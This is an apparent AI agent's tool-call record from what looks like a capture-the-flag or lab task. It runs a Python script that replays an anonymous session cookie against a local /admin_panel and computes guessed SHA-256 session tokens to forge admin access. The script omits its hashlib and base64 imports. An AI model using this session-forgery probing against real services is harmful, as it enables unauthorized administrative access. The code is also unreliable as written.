# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, threading, time, re, random\nHOST, PORT = \"127.0.0.1\", 32881\n\ndef recv_all(s, wait=0.5):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\n# get anonymous cookie\nc = socket.create_connection((HOST, PORT), timeout=10)\nc.sendall(b\"GET /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\n\\r\\n\")\nr = recv_all(c); c.close()\nm = re.search(rb\"Set-Cookie: session=([^;\\r\\n]+)\", r)\nprint(\"anon cookie present:\", bool(m))\ntok = m.group(1).decode() if m else \"\"\n\n# probe: anonymous token vs admin_panel\nc = socket.create_connection((HOST, PORT), timeout=10)\nc.sendall(f\"GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={tok}\\r\\n\\r\\n\".encode())\nd = recv_all(c); c.close()\nprint(\"anon admin_panel size:\", len(d.split(b\"\\r\\n\\r\\n\",1)[-1]))\n\n# token hash candidates for test session verification\ndef sess(username, admin):\n    raw = f\"{username}:{admin}\".encode()\n    h = hashlib.sha256(raw).digest()\n    return base64.urlsafe_b64encode(h).decode().rstrip(\"=\")\n\nfor u in [\"test\", \"admin\"]:\n    for a in [False, True]:\n        print(u, a, sess(u, a))\nEOF"},"identifier":"anon_cookie_hash_probe"}
```

